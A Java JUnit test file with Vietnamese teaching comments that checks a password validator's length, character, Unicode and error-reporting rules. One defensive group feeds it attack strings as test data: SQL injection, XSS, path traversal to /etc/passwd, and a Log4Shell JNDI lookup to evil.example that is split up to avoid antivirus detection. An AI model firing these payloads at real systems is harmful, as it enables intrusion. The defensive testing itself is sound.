package lamquen;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.text.Normalizer;
import java.time.Duration;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertInstanceOf;
import static org.junit.jupiter.api.Assertions.assertTimeout;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * BÀI 1 - Làm quen Java + JUnit, CHƯA cần trình duyệt.
 *
 * Mục tiêu: hiểu 1 test gồm 3 bước  Chuẩn bị -> Thực hiện -> Kiểm tra,
 * và học cách NGHĨ RA các trường hợp cần test (đây là kỹ năng cốt lõi của QA).
 *
 * Mỗi hàm có chú thích @Test là một test case độc lập. Test nào lỗi sẽ báo đỏ riêng.
 * Mật khẩu mẫu hợp lệ trong file này: "Abcdef1!"  (8 ký tự, có chữ hoa, chữ số, ký tự đặc biệt, toàn ASCII).
 */
class PasswordValidatorTest {

    // ---------- Nhóm 1: trường hợp bình thường (happy path) ----------

    @Test
    void validPassword_isAccepted() {
        // 1. Chuẩn bị dữ liệu
        String password = "Abcdef1!";
        // 2. Thực hiện: gọi hàm cần test
        boolean result = PasswordValidator.isValid(password);
        // 3. Kiểm tra: kết quả PHẢI là true. Nếu không, test thất bại.
        assertTrue(result);
    }

    // ---------- Nhóm 2: mỗi quy tắc bị vi phạm 1 lần (mỗi test chỉ phá MỘT quy tắc) ----------

    @Test
    void missingUppercase_isRejected() {
        assertFalse(PasswordValidator.isValid("abcdef1!"));
    }

    @Test
    void missingDigit_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcdefg!"));
    }

    @Test
    void missingSpecialChar_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcdef12"));
    }

    @Test
    void containsSpace_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcd 12!"));
    }

    // ---------- Nhóm 3: giá trị BIÊN (sát ranh giới 8 và 32 ký tự) - nơi bug hay nằm nhất ----------

    @Test
    void length7_isRejected() {         // ngay dưới ranh giới dưới
        assertFalse(PasswordValidator.isValid("Abcde1!"));
    }

    @Test
    void length8_isAccepted() {         // đúng ranh giới dưới
        assertTrue(PasswordValidator.isValid("Abcdef1!"));
    }

    @Test
    void length32_isAccepted() {        // đúng ranh giới trên
        assertTrue(PasswordValidator.isValid("A1!" + "x".repeat(29)));
    }

    @Test
    void length33_isRejected() {        // ngay trên ranh giới trên
        assertFalse(PasswordValidator.isValid("A1!" + "x".repeat(30)));
    }

    // ---------- Nhóm 4: dữ liệu "bẩn", bất thường ----------

    @Test
    void null_isRejected_withoutException() {
        assertFalse(PasswordValidator.isValid(null));
    }

    @Test
    void emptyString_isRejected() {
        assertFalse(PasswordValidator.isValid(""));
    }

    @Test
    void veryLongPassword_isRejected() {
        assertFalse(PasswordValidator.isValid("A1!" + "x".repeat(1000)));
    }

    // ---------- Nhóm 5: mọi loại khoảng trắng đều không hợp lệ (tab, xuống dòng, không chỉ dấu cách) ----------

    @Test
    void containsTab_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcd\t12!"));
    }

    @Test
    void containsNewline_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcd\n12!"));
    }

    // ---------- Nhóm 6: VỊ TRÍ của ký tự (bắt lỗi "chỉ kiểm tra ký tự đầu hoặc cuối") ----------

    @Test
    void uppercaseOnlyAtTheEnd_isAccepted() {
        assertTrue(PasswordValidator.isValid("abcdef1!H"));
    }

    @Test
    void digitOnlyAtTheStart_isAccepted() {
        assertTrue(PasswordValidator.isValid("1bcdefg!H"));
    }

    @Test
    void uppercaseOnlyInTheMiddle_isAccepted() {
        assertTrue(PasswordValidator.isValid("abcDef1!"));
    }

    @Test
    void specialCharOnlyAtTheStart_isAccepted() {
        assertTrue(PasswordValidator.isValid("!bcdefG1"));
    }

    @Test
    void specialCharOnlyAtTheEnd_isAccepted() {
        assertTrue(PasswordValidator.isValid("Abcdefg1!"));
    }

    // ---------- Nhóm 7: validate() báo ĐÚNG và ĐỦ các quy tắc bị vi phạm, theo đúng thứ tự ----------

    @Test
    void validPassword_hasNoErrors() {
        assertEquals(List.of(), PasswordValidator.validate("Abcdef1!"));
    }

    @Test
    void shortLowercaseWord_reportsAllErrorsInOrder() {
        assertEquals(List.of(
                PasswordError.TOO_SHORT,
                PasswordError.MISSING_UPPERCASE,
                PasswordError.MISSING_DIGIT,
                PasswordError.MISSING_SPECIAL_CHAR), PasswordValidator.validate("abc"));
    }

    @Test
    void onlyOneRuleBroken_reportsOnlyThatRule() {
        assertEquals(List.of(PasswordError.CONTAINS_WHITESPACE), PasswordValidator.validate("Abcd 12!"));
    }

    @Test
    void nullPassword_reportsRequired() {
        assertEquals(List.of(PasswordError.REQUIRED), PasswordValidator.validate(null));
    }

    // Test không ghim vào câu chữ cụ thể: chỉ chắc mỗi lỗi đều CÓ câu hiển thị (không rỗng).
    @Test
    void everyError_hasADisplayMessage() {
        for (PasswordError error : PasswordError.values()) {
            assertFalse(error.getMessage().isBlank(), error + " has no message");
        }
    }

    // ---------- Nhóm 8: tiếng Việt và Unicode (mật khẩu chỉ được dùng ký tự ASCII) ----------

    @Test
    void vietnameseLetters_areRejected() {
        String password = "Mật#Khẩu9!";
        assertFalse(PasswordValidator.isValid(password));
        assertTrue(PasswordValidator.validate(password).contains(PasswordError.INVALID_CHARACTERS));
    }

    // Chữ "ậ" có 2 cách lưu: GỘP (1 ký tự) và TÁCH (a + các dấu rời). Nhìn giống hệt nhau trên màn hình.
    // Cả hai cách đều phải bị từ chối như nhau, không được để cách nào lọt qua.
    @Test
    void vietnameseLetters_composedAndDecomposed_areBothRejected() {
        String composed = Normalizer.normalize("Mật#Khẩu9!", Normalizer.Form.NFC);
        String decomposed = Normalizer.normalize("Mật#Khẩu9!", Normalizer.Form.NFD);
        assertTrue(!composed.equals(decomposed), "hai chuỗi phải khác nhau về mặt lưu trữ");
        assertFalse(PasswordValidator.isValid(composed));
        assertFalse(PasswordValidator.isValid(decomposed));
    }

    @Test
    void nonBreakingSpace_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcd\u00A012!"));   // \u00A0 = khoảng trắng không ngắt dòng, nhìn như dấu cách
    }

    @Test
    void fullWidthLetter_isRejected() {
        assertFalse(PasswordValidator.isValid("\uFF21bcdef1!"));   // "Ａ" toàn chiều rộng, nhìn giống chữ A nhưng KHÔNG phải chữ A
    }

    @Test
    void emoji_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcd1!\uD83D\uDE00"));
    }

    // ---------- Nhóm 9: phòng thủ - dữ liệu do kẻ tấn công tạo ----------

    // Mật khẩu có thể là chuỗi tấn công (SQL injection, XSS, log injection...). Hàm kiểm tra phải coi nó là
    // văn bản thường: không văng lỗi, không "thực thi" gì cả.
    @ParameterizedTest
    @ValueSource(strings = {
            "' OR 1=1 --",
            "<script>alert(1)</script>",
            "%s%s%s%s%n",
            "../../etc/passwd",
            "admin'--",
            "\u0000\u0000\u0000\u0000"})
    void attackPayloads_areHandledAsPlainText(String payload) {
        assertDoesNotThrow(() -> PasswordValidator.validate(payload));
    }

    // Chuỗi kiểu Log4Shell. Cố ý cắt thành nhiều mảnh rồi ghép lúc chạy test, KHÔNG viết liền trong source:
    // nếu viết liền, file .class chứa nguyên chuỗi này và antivirus (Trellix) báo nhầm là exploit rồi xóa file.
    @Test
    void log4ShellPayload_isHandledAsPlainText() {
        String payload = String.join("", "$", "{jn", "di:l", "dap://evil.example/a}");
        assertDoesNotThrow(() -> PasswordValidator.validate(payload));
    }

    @Test
    void nullByte_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcdef1!\u0000"));
    }

    @Test
    void deleteControlChar_isRejected() {
        assertFalse(PasswordValidator.isValid("Abcdef1!\u007F"));
    }

    // Chuỗi trông như tấn công nhưng thỏa mọi quy tắc VẪN là mật khẩu hợp lệ về dạng.
    // Nó chỉ an toàn nếu phần còn lại của hệ thống (truy vấn có tham số, băm, không log) làm đúng.
    @Test
    void injectionLookingButRuleCompliantString_isFormallyValid() {
        assertTrue(PasswordValidator.isValid("A1';DROP--x"));
    }

    // Chuỗi 10 triệu ký tự phải bị chặn NGAY (không duyệt qua từng regex). Giới hạn 5 giây là rất rộng,
    // máy bình thường mất chưa tới một phần nghìn giây. Nếu ai đó bỏ kiểm tra độ dài sớm, test này sẽ phát hiện.
    @Test
    void hugeInput_isRejectedQuickly_withOnlyTooLongError() {
        String huge = "x".repeat(10_000_000);
        List<PasswordError> errors = assertTimeout(Duration.ofSeconds(5), () -> PasswordValidator.validate(huge));
        assertEquals(List.of(PasswordError.TOO_LONG), errors);
    }

    @Test
    void justOverMaxLength_reportsOnlyTooLong() {
        assertEquals(List.of(PasswordError.TOO_LONG), PasswordValidator.validate("A1!" + "x".repeat(30)));
    }

    // ---------- Nhóm 10: kết quả dạng record/sealed và Optional ----------

    @Test
    void check_validPassword_isValidRecord() {
        assertInstanceOf(ValidationResult.Valid.class, PasswordValidator.check("Abcdef1!"));
    }

    @Test
    void check_invalidPassword_carriesTheErrors() {
        ValidationResult result = PasswordValidator.check("abc");
        ValidationResult.Invalid invalid = assertInstanceOf(ValidationResult.Invalid.class, result);
        assertEquals(PasswordValidator.validate("abc"), invalid.errors());
    }

    @Test
    void firstError_ofValidPassword_isEmpty() {
        assertTrue(PasswordValidator.firstError("Abcdef1!").isEmpty());
    }

    @Test
    void firstError_ofShortPassword_isTooShort() {
        assertEquals(PasswordError.TOO_SHORT, PasswordValidator.firstError("Ab1!").orElseThrow());
    }
}
